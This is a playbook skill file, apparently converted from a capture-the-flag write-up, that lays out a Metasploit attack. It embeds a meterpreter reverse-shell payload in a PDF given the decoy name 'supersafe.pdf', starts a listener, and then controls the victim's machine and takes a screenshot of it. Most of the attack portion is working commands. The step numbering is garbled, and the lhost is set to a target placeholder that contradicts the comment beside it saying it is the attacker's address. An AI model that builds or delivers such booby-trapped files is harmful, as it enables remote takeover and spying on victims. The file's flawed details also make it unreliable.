---
id: challenge-adobe-pdf-attack-ba5365
name: adobe pdf attack
description: The PDF created by this process can be easily detected by modern Windows built-in antivirus. So this exploitation may be not useful for attackers.
category: pwn
triggers: [adobe pdf attack, general, unknown, adobe, pdf, attack]
tools: [file]
artifacts: [.pdf]
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: jesusgavancho-exploit-notes-2725948b3bef
source_type: challenge
version: 1.0.0
level: advanced
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# adobe pdf attack

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-exploit-notes-2725948b3bef.json` (`TECH-70CBCA9BD8668F15`)
**Source validation:** `imported`

## When to use

- adobe pdf attack
- general
- Unknown

## Steps

### 1. 1. Create a PDF

Attackers can create a malicious PDF using metasploit.

```bash
msfconsole

msf> use exploit/windows/fileformat/adobe_pdf_embedded_exe
# Set payload for windows if target machine is windows
msf> set payload windows/x64/meterpreter/reverse_tcp
# Set the attacker's ip address
msf> set lhost {target_ip}
# Change filename
msf> set filename supersafe.pdf
# Optionally, the custom PDF can be used
msf> set infilename /path/to/custom.pdf
msf> exploit
```

### 2. 3. Start Listener in Attacker’s Machine

To receive incoming connection from target machine, attackers start a listener in their machine.

```bash
msf> use exploit/multi/handler
# Match the payload when PDF was created
msf> set payload windows/x64/meterpreter/reverse_tcp
# Set the attacker's ip address
msf> set lhost {target_ip}
msf> exploit
```

### 3. 4. Reverse Shell

When a victim open the PDF using Adobe Reader, this file starts a reverse shell to connect the attacker’s machine. After that, attackers can control the victim’s machine in their terminal.

```bash
# In metasploit session

meterpreter> pwd
# Take a screenshot of the victim's screen
meterpreter> screenshot
```

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
